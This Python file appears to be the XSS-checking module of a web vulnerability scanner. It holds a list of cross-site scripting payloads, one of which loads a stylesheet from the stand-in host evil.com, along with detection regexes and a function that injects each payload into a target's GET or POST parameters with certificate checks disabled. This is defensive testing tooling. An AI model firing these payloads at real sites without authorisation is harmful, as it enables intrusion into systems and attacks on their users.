import requests
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
import re

# Comprehensive XSS payloads for higher detection accuracy
XSS_PAYLOADS = [
    # Basic script injection
    "<script>alert(1)</script>",
    "<script>alert('XSS')</script>",
    "<SCRIPT>alert('XSS')</SCRIPT>",
    
    # Event handlers
    "<img src=x onerror=alert(1)>",
    "<img src=x onerror=\"alert('XSS')\">",
    "<svg onload=alert(1)>",
    "<body onload=alert(1)>",
    "<iframe onload=alert(1)>",
    
    # Encoded payloads
    "<img src=x onerror=\"alert(String.fromCharCode(88,83,83))\">",
    
    # Quote breaking
    "\"'><script>alert(1)</script>",
    "'\"><script>alert(1)</script>",
    "'><img src=x onerror=alert(1)>",
    
    # Input variations
    "<input onfocus=alert(1) autofocus>",
    "<select onfocus=alert(1) autofocus>",
    "<textarea onfocus=alert(1) autofocus>",
    
    # Style-based
    "<style>@import'http://evil.com/xss.css';</style>",
    "<style>body{background:url('javascript:alert(1)')}</style>",
    
    # Link-based
    "<a href=\"javascript:alert(1)\">click</a>",
    "<a href='javascript:alert(1)'>click</a>",
    
    # HTML entities and encoding
    "&#60;script&#62;alert(1)&#60;/script&#62;",
    
    # Case variations
    "<ScRiPt>alert(1)</ScRiPt>",
    
    # Additional vectors
    "<img src=. onerror='alert(1)'>",
    "<marquee onstart=alert(1)>",
    "<details open ontoggle=alert(1)>",
    
    # Data URIs
    "<object data=\"data:text/html,<script>alert(1)</script>\">",
]

# Patterns to detect XSS in response
XSS_DETECTION_PATTERNS = [
    r"<script[^>]*>.*?</script>",
    r"on\w+\s*=",
    r"javascript:",
    r"<img[^>]*onerror",
    r"<svg[^>]*onload",
]

def _send_get(url, timeout=10):
    """Send GET request with timeout"""
    return requests.get(
        url, 
        timeout=timeout, 
        verify=False,
        allow_redirects=False
    )

def _send_post(url, data, timeout=10):
    """Send POST request with timeout"""
    return requests.post(
        url, 
        data=data, 
        timeout=timeout, 
        verify=False,
        allow_redirects=False
    )

def check_xss(url, params, method="GET"):
    """
    Check for Cross-Site Scripting (XSS) vulnerabilities
    Tests for both Reflected and Stored XSS
    
    Args:
        url: Target URL
        params: List of parameter names to test
        method: HTTP method (GET or POST)
    
    Returns:
        List of findings (each finding is a dict with vulnerability details)
    """
    findings = []
    tested_params = set()
    
    for param in params:
        if param in tested_params:
            continue
        tested_params.add(param)
        
        found_vuln = False
        
        for payload in XSS_PAYLOADS:
            if found_vuln:
                break
            
            try:
                if method.upper() == "GET":
                    parsed = urlparse(url)
                    qs = parse_qs(parsed.query, keep_blank_values=True)
                    
                    # Only test params that are already in the query string
                    if param not in qs:
                        continue
                    
                    # Inject payload
                    qs[param] = [payload]
                    new_query = urlencode(qs, doseq=True)
                    new_url = urlunparse(parsed._replace(query=new_query))
                    
                    resp = _send_get(new_url)
                    attack_url = new_url
                    
                else:  # POST
                    data = {p: "test" for p in params}
                    data[param] = payload
                    resp = _send_post(url, data)
                    attack_url = url
                
                body = resp.text
                
                # Check if payload is reflected in response (Reflected XSS)
                if payload in body:
                    findings.append({
                        "type": "Cross-Site Scripting (XSS)",
                        "xss_type": "Reflected",
                        "url": url,
                        "attack_url": attack_url,
                        "param": param,
                        "payload": payload,
                        "evidence": "Payload reflected in response",
                        "response_contains": "Yes",
                        "http_code": resp.status_code,
                    })
                    found_vuln = True
                    break
                
                # Check if dangerous patterns are present (might indicate encoding/context escaping)
                # This helps identify potential stored XSS or other issues
                for pattern in XSS_DETECTION_PATTERNS:
                    if re.search(pattern, body, re.IGNORECASE):
                        # Only report if it looks like actual code, not just content
                        if payload[:10].lower() in body.lower():
                            findings.append({
                                "type": "Cross-Site Scripting (XSS)",
                                "xss_type": "Potential (Pattern Match)",
                                "url": url,
                                "attack_url": attack_url,
                                "param": param,
                                "payload": payload,
                                "evidence": "Dangerous pattern detected in response",
                                "pattern": pattern,
                                "http_code": resp.status_code,
                            })
                            found_vuln = True
                            break
                            
            except requests.exceptions.Timeout:
                continue
            except requests.exceptions.RequestException:
                continue
            except Exception as e:
                print(f"[!] Error testing {param}: {type(e).__name__}")
                continue
    
    return findings
